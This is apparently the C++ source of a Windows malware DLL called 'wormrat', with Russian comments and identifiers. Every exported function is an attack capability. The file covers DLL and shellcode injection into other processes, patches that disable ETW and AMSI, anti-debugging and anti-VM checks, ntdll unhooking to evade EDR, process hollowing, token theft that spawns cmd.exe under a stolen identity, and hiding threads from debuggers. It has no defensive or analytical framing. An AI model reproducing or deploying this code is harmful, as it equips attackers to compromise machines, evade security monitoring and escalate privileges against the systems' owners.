#define WORM_EXPORTS
#include "wormrat.h"
#include <tlhelp32.h>
#include <psapi.h>
#include <intrin.h>
#include <string>
#include <vector>
#include <cstring>
#include <algorithm>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")

// ============================================================
// УТИЛИТЫ
// ============================================================
static DWORD найти_процесс(const char* имя) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    DWORD pid = 0;
    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, имя) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

// ============================================================
// INJECT DLL
// ============================================================
WORM_API int inject_dll(DWORD pid, const char* dll_path) {
    if (!pid || !dll_path) return 0;

    // проверка разрядности
    BOOL self64 = FALSE, target64 = FALSE;
    IsWow64Process(GetCurrentProcess(), &self64);
    HANDLE hCheck = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (hCheck) {
        IsWow64Process(hCheck, &target64);
        CloseHandle(hCheck);
    }
    if ((self64 && !target64) || (!self64 && target64)) return 0;

    HANDLE hProc = OpenProcess(
        PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
        PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
        FALSE, pid);
    if (!hProc) return 0;

    SIZE_T len = strlen(dll_path) + 1;
    LPVOID remote = VirtualAllocEx(hProc, NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) { CloseHandle(hProc); return 0; }

    if (!WriteProcessMemory(hProc, remote, dll_path, len, NULL)) {
        VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 0;
    }

    HMODULE k32 = GetModuleHandleA("kernel32.dll");
    if (!k32) {
        VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 0;
    }
    FARPROC load = GetProcAddress(k32, "LoadLibraryA");
    if (!load) {
        VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 0;
    }

    HANDLE hThread = CreateRemoteThread(hProc, NULL, 0,
        (LPTHREAD_START_ROUTINE)load, remote, 0, NULL);
    if (!hThread) {
        VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 0;
    }
    WaitForSingleObject(hThread, 5000);
    CloseHandle(hThread);
    VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
    CloseHandle(hProc);
    return 1;
}

// ============================================================
// INJECT SHELLCODE
// ============================================================
WORM_API int inject_shellcode(DWORD pid, const unsigned char* sc, SIZE_T size) {
    if (!pid || !sc || !size) return 0;
    HANDLE hProc = OpenProcess(
        PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
        PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
        FALSE, pid);
    if (!hProc) return 0;

    // Выделяем RW, пишем, потом меняем на RX — меньше палева для EDR
    LPVOID remote = VirtualAllocEx(hProc, NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) { CloseHandle(hProc); return 0; }

    if (!WriteProcessMemory(hProc, remote, sc, size, NULL)) {
        VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 0;
    }

    DWORD oldProt = 0;
    if (!VirtualProtectEx(hProc, remote, size, PAGE_EXECUTE_READ, &oldProt)) {
        VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 0;
    }

    HANDLE hThread = CreateRemoteThread(hProc, NULL, 0,
        (LPTHREAD_START_ROUTINE)remote, NULL, 0, NULL);
    if (!hThread) {
        VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 0;
    }
    WaitForSingleObject(hThread, 5000);
    CloseHandle(hThread);
    CloseHandle(hProc);
    return 1;
}

// ============================================================
// ETW PATCH (xor eax, eax; ret)
// ============================================================
WORM_API int patch_etw() {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return 0;
    FARPROC etw = GetProcAddress(ntdll, "EtwEventWrite");
    if (!etw) return 0;

    DWORD oldProt = 0;
    if (!VirtualProtect((LPVOID)etw, 8, PAGE_EXECUTE_READWRITE, &oldProt)) return 0;

    unsigned char patch[3] = { 0x31, 0xC0, 0xC3 }; // xor eax, eax; ret
    memcpy((void*)etw, patch, 3);

    VirtualProtect((LPVOID)etw, 8, oldProt, &oldProt);
    return 1;
}

// ============================================================
// AMSI PATCH
// ============================================================
WORM_API int patch_amsi() {
    HMODULE amsi = LoadLibraryA("amsi.dll");
    if (!amsi) return 0;
    FARPROC scan = GetProcAddress(amsi, "AmsiScanBuffer");
    if (!scan) return 0;

    DWORD oldProt = 0;
    if (!VirtualProtect((LPVOID)scan, 8, PAGE_EXECUTE_READWRITE, &oldProt)) return 0;

    unsigned char patch[7] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3, 0x90 };
    memcpy((void*)scan, patch, 7);

    VirtualProtect((LPVOID)scan, 8, oldProt, &oldProt);
    return 1;
}

// ============================================================
// ANTI DEBUG (IsDebuggerPresent + CheckRemote + PEB + NtQuery)
// ============================================================
WORM_API int anti_debug() {
    int признаки = 0;
    if (IsDebuggerPresent()) признаки++;
    BOOL remote = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
    if (remote) признаки++;

    // PEB->BeingDebugged
#ifdef _WIN64
    DWORD_PTR peb = __readgsqword(0x60);
#else
    DWORD_PTR peb = __readfsdword(0x30);
#endif
    if (peb) {
        unsigned char beingDebugged = 0;
        ReadProcessMemory(GetCurrentProcess(), (LPVOID)(peb + 2), &beingDebugged, 1, NULL);
        if (beingDebugged) признаки++;
    }

    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (ntdll) {
        typedef LONG (NTAPI *NtQueryInformationProcess_t)(HANDLE, ULONG, PVOID, ULONG, PULONG);
        auto NtQueryInformationProcess = (NtQueryInformationProcess_t)
            GetProcAddress(ntdll, "NtQueryInformationProcess");
        if (NtQueryInformationProcess) {
            DWORD_PTR debugPort = 0;
            ULONG retLen = 0;
            NtQueryInformationProcess(GetCurrentProcess(), 7, &debugPort, sizeof(debugPort), &retLen);
            if (debugPort != 0) признаки++;
        }
    }
    return признаки;
}

// ============================================================
// ANTI VM (cpuid + реестр Disk\Enum)
// ============================================================
WORM_API int anti_vm() {
    int признаки = 0;

    int cpuInfo[4] = {0};
    __cpuid(cpuInfo, 1);
    if (cpuInfo[2] & (1 << 31)) признаки++;

    HKEY hKey = NULL;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Services\\Disk\\Enum", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        char buf[256] = {0};
        DWORD len = sizeof(buf);
        DWORD type = 0;
        if (RegQueryValueExA(hKey, "0", NULL, &type, (LPBYTE)buf, &len) == ERROR_SUCCESS) {
            if (type == REG_SZ) {
                std::string s(buf);
                if (s.find("VBOX") != std::string::npos ||
                    s.find("VMWARE") != std::string::npos ||
                    s.find("QEMU") != std::string::npos) признаки++;
            }
        }
        RegCloseKey(hKey);
    }
    return признаки;
}

// ============================================================
// UNHOOK NTDLL
// ============================================================
WORM_API int unhook_ntdll() {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return 0;

    char path[MAX_PATH] = {0};
    GetSystemDirectoryA(path, MAX_PATH);
    strcat_s(path, MAX_PATH, "\\ntdll.dll");

    HANDLE hFile = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return 0;

    DWORD fileSize = GetFileSize(hFile, NULL);
    if (fileSize == INVALID_FILE_SIZE) { CloseHandle(hFile); return 0; }

    std::vector<unsigned char> clean(fileSize);
    DWORD read = 0;
    if (!ReadFile(hFile, clean.data(), fileSize, &read, NULL)) {
        CloseHandle(hFile);
        return 0;
    }
    CloseHandle(hFile);

    auto* dos = (IMAGE_DOS_HEADER*)clean.data();
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;
    auto* nt = (IMAGE_NT_HEADERS*)(clean.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return 0;

    auto* section = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, section++) {
        if (strncmp((char*)section->Name, ".text", 5) == 0) {
            DWORD oldProt = 0;
            LPVOID target = (LPVOID)((BYTE*)ntdll + section->VirtualAddress);
            DWORD sizeToCopy = min(section->SizeOfRawData, section->Misc.VirtualSize);
            VirtualProtect(target, sizeToCopy, PAGE_EXECUTE_READWRITE, &oldProt);
            memcpy(target, clean.data() + section->PointerToRawData, sizeToCopy);
            VirtualProtect(target, sizeToCopy, oldProt, &oldProt);
            return 1;
        }
    }
    return 0;
}

// ============================================================
// PROCESS HOLLOWING
// ============================================================
WORM_API int hollow_process(const char* target_exe, const char* payload_exe) {
    if (!target_exe || !payload_exe) return 0;

    HANDLE hFile = CreateFileA(payload_exe, GENERIC_READ, FILE_SHARE_READ, NULL,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return 0;
    DWORD payloadSize = GetFileSize(hFile, NULL);
    if (payloadSize == INVALID_FILE_SIZE || payloadSize == 0) {
        CloseHandle(hFile);
        return 0;
    }
    std::vector<unsigned char> payload(payloadSize);
    DWORD read = 0;
    ReadFile(hFile, payload.data(), payloadSize, &read, NULL);
    CloseHandle(hFile);

    STARTUPINFOA si = {0};
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi = {0};
    if (!CreateProcessA(target_exe, NULL, NULL, NULL, FALSE,
        CREATE_SUSPENDED, NULL, NULL, &si, &pi)) return 0;

    CONTEXT ctx = {0};
    ctx.ContextFlags = CONTEXT_FULL;
    if (!GetThreadContext(pi.hThread, &ctx)) {
        TerminateProcess(pi.hProcess, 0);
        return 0;
    }

    DWORD_PTR peb = ctx.Ebx;
#ifdef _WIN64
    peb = ctx.Rdx;
#endif
    DWORD_PTR imageBase = 0;
    ReadProcessMemory(pi.hProcess, (LPVOID)(peb + 8), &imageBase, sizeof(imageBase), NULL);

    auto* dos = (IMAGE_DOS_HEADER*)payload.data();
    auto* nt = (IMAGE_NT_HEADERS*)(payload.data() + dos->e_lfanew);
    DWORD sizeOfImage = nt->OptionalHeader.SizeOfImage;

    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    typedef LONG (NTAPI *NtUnmapViewOfSection_t)(HANDLE, PVOID);
    auto NtUnmapViewOfSection = (NtUnmapViewOfSection_t)
        GetProcAddress(ntdll, "NtUnmapViewOfSection");
    if (NtUnmapViewOfSection) {
        NtUnmapViewOfSection(pi.hProcess, (PVOID)imageBase);
    }

    LPVOID remote = VirtualAllocEx(pi.hProcess, (LPVOID)imageBase, sizeOfImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remote) {
        TerminateProcess(pi.hProcess, 0);
        return 0;
    }

    WriteProcessMemory(pi.hProcess, remote, payload.data(),
        nt->OptionalHeader.SizeOfHeaders, NULL);

    auto* section = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, section++) {
        LPVOID dest = (LPVOID)((BYTE*)remote + section->VirtualAddress);
        WriteProcessMemory(pi.hProcess, dest,
            payload.data() + section->PointerToRawData,
            section->SizeOfRawData, NULL);
    }

    DWORD_PTR newImageBase = (DWORD_PTR)remote;
    WriteProcessMemory(pi.hProcess, (LPVOID)(peb + 8), &newImageBase, sizeof(newImageBase), NULL);

#ifdef _WIN64
    ctx.Rcx = (DWORD_PTR)remote + nt->OptionalHeader.AddressOfEntryPoint;
#else
    ctx.Eax = (DWORD)remote + nt->OptionalHeader.AddressOfEntryPoint;
#endif
    SetThreadContext(pi.hThread, &ctx);

    ResumeThread(pi.hThread);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 1;
}

// ============================================================
// TOKEN STEAL
// ============================================================
WORM_API int steal_token(DWORD pid) {
    if (!pid) return 0;
    HANDLE hProc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!hProc) return 0;

    HANDLE hToken = NULL;
    if (!OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_ASSIGN_PRIMARY, &hToken)) {
        CloseHandle(hProc);
        return 0;
    }

    HANDLE hDup = NULL;
    if (!DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL,
        SecurityImpersonation, TokenPrimary, &hDup)) {
        CloseHandle(hToken);
        CloseHandle(hProc);
        return 0;
    }

    if (!ImpersonateLoggedOnUser(hDup)) {
        CloseHandle(hDup);
        CloseHandle(hToken);
        CloseHandle(hProc);
        return 0;
    }

    STARTUPINFOA si = {0};
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi = {0};
    CreateProcessAsUserA(hDup, "cmd.exe", NULL, NULL, NULL, FALSE,
        CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi);

    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (pi.hThread) CloseHandle(pi.hThread);
    RevertToSelf();

    CloseHandle(hDup);
    CloseHandle(hToken);
    CloseHandle(hProc);
    return 1;
}

// ============================================================
// HIDE THREAD (NtSetInformationThread ThreadHideFromDebugger)
// ============================================================
WORM_API int hide_thread() {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return 0;
    typedef LONG (NTAPI *NtSetInformationThread_t)(HANDLE, ULONG, PVOID, ULONG);
    auto NtSetInformationThread = (NtSetInformationThread_t)
        GetProcAddress(ntdll, "NtSetInformationThread");
    if (!NtSetInformationThread) return 0;
    LONG st = NtSetInformationThread(GetCurrentThread(), 0x11, NULL, 0);
    return st == 0 ? 1 : 0;
}

// ============================================================
// DLL ENTRY
// ============================================================
BOOL APIENTRY DllMain(HMODULE, DWORD, LPVOID) {
    return TRUE;
}
